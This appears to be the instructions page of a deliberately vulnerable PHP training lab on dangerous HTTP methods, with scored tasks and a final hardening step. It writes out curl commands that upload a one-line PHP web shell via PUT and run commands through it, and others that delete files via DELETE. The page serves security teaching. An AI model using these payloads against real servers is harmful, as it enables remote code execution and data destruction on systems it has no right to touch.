<?php
// © 2026 NullTack — nulltack.com
// For authorised use only. See LICENSE.
//
// NullTack HTTP Methods Lab — dashboard / instructions page.
// Deliberately vulnerable training target. Run on localhost / XAMPP only.

$methods = ['GET','HEAD','POST','PUT','DELETE','OPTIONS','TRACE','PATCH'];
$uploadDir = __DIR__ . DIRECTORY_SEPARATOR . 'uploads';
$files = array_values(array_diff(scandir($uploadDir) ?: [], ['.', '..', '.gitkeep', 'index.html']));
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="author" content="NullTack — nulltack.com">
<title>NullTack · Dangerous HTTP Methods Lab</title>
<style>
  :root{
    --orange:#FF8C00; --navy:#0D1B3E; --white:#FFFFFF; --gray-bg:#F4F6FB;
    --text:#111827; --muted:#6B7280; --link:#1D4ED8; --code:#1E293B;
  }
  *{box-sizing:border-box}
  body{margin:0;font-family:"Segoe UI",system-ui,Arial,sans-serif;background:var(--gray-bg);color:var(--text);line-height:1.5}
  header{background:var(--navy);color:#fff;padding:22px 28px;display:flex;align-items:center;gap:16px;border-bottom:4px solid var(--orange)}
  header .logo{display:flex;align-items:flex-end;gap:5px}
  header .logo .trap{width:52px;height:14px;background:var(--orange);clip-path:polygon(12% 0,88% 0,100% 100%,0 100%);margin-bottom:3px}
  header .logo .hexrow{display:flex;gap:5px}
  header .logo .hex{width:20px;height:22px;background:var(--orange);clip-path:polygon(50% 0,100% 25%,100% 75%,50% 100%,0 75%,0 25%)}
  header h1{font-size:20px;margin:0;font-weight:700;letter-spacing:.3px}
  header .tag{color:var(--orange);font-size:12px;font-weight:700;text-transform:uppercase;letter-spacing:1px}
  .wrap{max-width:980px;margin:0 auto;padding:26px 28px 60px}
  h2{font-weight:700;color:var(--navy);border-bottom:2px solid var(--orange);padding-bottom:6px;margin-top:34px}
  h3{font-weight:700;color:var(--text);margin-top:24px}
  .warn{background:#FFF7ED;border:1px solid var(--orange);border-left:5px solid var(--orange);padding:14px 16px;border-radius:6px;margin:18px 0}
  .warn b{color:#9A3412}
  .card{background:#fff;border:1px solid #E5E7EB;border-radius:8px;padding:18px 20px;margin:16px 0;box-shadow:0 1px 2px rgba(0,0,0,.04)}
  code,pre{font-family:"Courier New",monospace}
  pre{background:var(--code);color:#fff;border-left:4px solid var(--orange);padding:12px 14px;border-radius:6px;overflow-x:auto;font-size:13.5px}
  pre .c{color:#FFB454}
  table{border-collapse:collapse;width:100%;margin:14px 0;font-size:14px}
  th{background:var(--navy);color:#fff;text-align:left;padding:9px 11px}
  td{padding:9px 11px;border-top:1px solid #E5E7EB}
  tr:nth-child(even) td{background:#F9FAFB}
  .pill{display:inline-block;padding:2px 9px;border-radius:999px;font-size:12px;font-weight:700}
  .on{background:#FEE2B3;color:#9A3412}
  .off{background:#E5E7EB;color:#374151}
  a{color:var(--link);text-decoration:none}
  a:hover{text-decoration:underline}
  .flist li{font-family:"Courier New",monospace}
  footer{background:var(--navy);color:#cbd5e1;text-align:center;padding:16px;font-size:13px;font-style:italic}
  footer a{color:var(--orange)}
  .btn{display:inline-block;background:var(--orange);color:#fff;font-weight:700;padding:9px 16px;border-radius:6px;margin-top:8px}
</style>
</head>
<body>
<header>
  <div class="logo" aria-label="NullTack">
    <div style="display:flex;flex-direction:column;align-items:center">
      <div class="trap"></div>
      <div class="hexrow"><div class="hex"></div><div class="hex"></div></div>
    </div>
  </div>
  <div>
    <div class="tag">Cybersecurity Training Platform</div>
    <h1>Dangerous HTTP Methods — Lab Target</h1>
  </div>
</header>

<div class="wrap">

  <div class="warn">
    <b>Authorised lab use only.</b> This application is <b>deliberately vulnerable</b>. Run it on
    <code>localhost</code> (XAMPP) only. Never expose it to a public network, a shared host, or the internet.
    You are attacking your own instance.
  </div>

  <p><b>Hack to Learn. Learn to Defend.</b> This target teaches you to find and exploit misconfigured HTTP
  methods, then shut them down. Point your tools at your own instance and work the tasks in order.</p>

  <h2>Target</h2>
  <p>Base URL on your machine: <code>http://&lt;TARGET_IP&gt;/nulltack-http-methods-lab/</code><br>
  Vulnerable endpoint: <code>http://&lt;TARGET_IP&gt;/nulltack-http-methods-lab/api.php/&lt;resource&gt;</code></p>
  <p class="muted" style="color:var(--muted)">On a default XAMPP install <code>&lt;TARGET_IP&gt;</code> is <code>localhost</code> or <code>127.0.0.1</code>. The target also answers private LAN/VM addresses (<code>10.x</code>, <code>172.16–31.x</code>, <code>192.168.x</code>), so you can attack your own instance across a VM. Public addresses are refused — this app never leaves your lab.</p>

  <h2>Using Burp Suite</h2>
  <p>Drive every request below through Burp so you can intercept, tamper and replay.</p>
  <ol>
    <li>Set your browser (or <code>curl -x http://127.0.0.1:8080</code>) to proxy through Burp at <code>127.0.0.1:8080</code>.</li>
    <li>Add <code>http://&lt;TARGET_IP&gt;/nulltack-http-methods-lab/</code> to <b>Target → Scope</b>.</li>
    <li>In <b>Proxy → Intercept</b>, catch a normal <code>GET</code>, then right-click → <b>Change request method</b> to flip it to PUT, DELETE, OPTIONS or TRACE.</li>
    <li>Send it to <b>Repeater</b> (<kbd>Ctrl+R</kbd>) to edit the body and resource name and fire it repeatedly.</li>
  </ol>
  <div class="warn">
    <b>Two ways to name the resource</b> — both work, pick whichever is easier to edit in Repeater:
    <br>Path form: <code>PUT /nulltack-http-methods-lab/api.php/shell.php</code>
    <br>Query form: <code>PUT /nulltack-http-methods-lab/api.php?r=shell.php</code> &nbsp;(use this if your XAMPP ignores <code>AcceptPathInfo</code>)
  </div>

  <h2>Enabled methods on <code>api.php</code></h2>
  <table>
    <tr><th>Method</th><th>State in this lab</th><th>What it does here</th></tr>
    <tr><td>GET / HEAD</td><td><span class="pill on">ENABLED</span></td><td>Read a resource from <code>/uploads</code></td></tr>
    <tr><td>POST</td><td><span class="pill on">ENABLED</span></td><td>Create a resource (form-style)</td></tr>
    <tr><td>PUT</td><td><span class="pill on">ENABLED</span></td><td><b>Writes the raw body to <code>/uploads/&lt;name&gt;</code> — upload a web shell</b></td></tr>
    <tr><td>DELETE</td><td><span class="pill on">ENABLED</span></td><td>Removes a resource from <code>/uploads</code></td></tr>
    <tr><td>OPTIONS</td><td><span class="pill on">ENABLED</span></td><td>Advertises every method (info leak)</td></tr>
    <tr><td>TRACE</td><td><span class="pill on">ENABLED</span></td><td>Echoes your request back (Cross-Site Tracing / XST)</td></tr>
    <tr><td>CONNECT</td><td><span class="pill off">DETECT-ONLY</span></td><td>Explained below — not proxied (would abuse third parties)</td></tr>
  </table>

  <h2>Tasks</h2>

  <h3>Task 1 — Enumerate the methods (15 pts)</h3>
  <p>Ask the server what it allows. Record the <code>Allow:</code> header.</p>
  <pre>curl -i -X OPTIONS http://&lt;TARGET_IP&gt;/nulltack-http-methods-lab/api.php/<span class="c">test</span></pre>
  <p>Cross-check with Nmap's <code>http-methods</code> script and with Burp Suite's method tampering.</p>
  <pre>nmap -p 80 --script http-methods --script-args http-methods.url-path=/nulltack-http-methods-lab/ &lt;TARGET_IP&gt;</pre>

  <h3>Task 2 — Upload a web shell with PUT (30 pts)</h3>
  <p>PUT is enabled and writes into a web-reachable directory. Upload a PHP shell, then run commands.</p>
  <pre>curl -i -X PUT --data <span class="c">'&lt;?php echo shell_exec($_GET["c"]); ?&gt;'</span> \
  http://&lt;TARGET_IP&gt;/nulltack-http-methods-lab/api.php/shell.php

curl <span class="c">"http://&lt;TARGET_IP&gt;/nulltack-http-methods-lab/uploads/shell.php?c=whoami"</span></pre>
  <p>In Burp: intercept a GET, use <b>Change request method</b> to flip it to PUT, set the path to <code>/api.php/shell.php</code> (or <code>/api.php?r=shell.php</code>), put the shell in the body, forward it, then request the uploaded file. Capture the output of <code>whoami</code> and a directory listing as proof.</p>

  <h3>Task 3 — Delete a resource with DELETE (20 pts)</h3>
  <p>First create a victim file, then remove it to prove unauthorised deletion / DoS.</p>
  <pre>curl -i -X PUT --data <span class="c">'victim data'</span> http://&lt;TARGET_IP&gt;/nulltack-http-methods-lab/api.php/report.txt
curl -i -X DELETE http://&lt;TARGET_IP&gt;/nulltack-http-methods-lab/api.php/report.txt</pre>

  <h3>Task 4 — Cross-Site Tracing with TRACE (15 pts)</h3>
  <p>Send a TRACE request with a custom header and confirm the server echoes it back.</p>
  <pre>curl -i -X TRACE -H <span class="c">"X-Secret: nulltack-xst"</span> http://&lt;TARGET_IP&gt;/nulltack-http-methods-lab/api.php/</pre>
  <p>Explain in one line why an echoed request plus an injected header is dangerous for session cookies.</p>

  <h3>Task 5 — Reason about CONNECT (10 pts)</h3>
  <p>CONNECT turns a server into a tunnel. Probe how this target answers, then explain why a working open
  proxy is a network-wide risk and why this lab refuses to act as one.</p>
  <pre>curl -i -X CONNECT http://&lt;TARGET_IP&gt;/nulltack-http-methods-lab/api.php/</pre>

  <h3>Task 6 — Harden it (10 pts)</h3>
  <p>Open the mitigated build and show the exact config that blocks Tasks 2–4:</p>
  <p><a class="btn" href="hardened/">Open the hardened build →</a></p>

  <h2>Current contents of /uploads</h2>
  <div class="card">
    <?php if (!$files): ?>
      <p class="muted" style="color:var(--muted)">Empty. Nothing uploaded yet.</p>
    <?php else: ?>
      <ul class="flist">
        <?php foreach ($files as $f): ?>
          <li><a href="uploads/<?= rawurlencode($f) ?>"><?= htmlspecialchars($f) ?></a></li>
        <?php endforeach; ?>
      </ul>
    <?php endif; ?>
    <p style="margin-bottom:0"><a href="reset.php">↺ Reset lab (clear /uploads)</a></p>
  </div>

  <h2>Scoring</h2>
  <p>Worksheet is marked out of <b>100</b>: Task 1 (15) · Task 2 (30) · Task 3 (20) · Task 4 (15) · Task 5 (10) · Task 6 (10). Capture every command and its full response as evidence.</p>

</div>

<footer>© 2026 NullTack — <a href="https://nulltack.com">nulltack.com</a> · For authorised use only</footer>
</body>
</html>
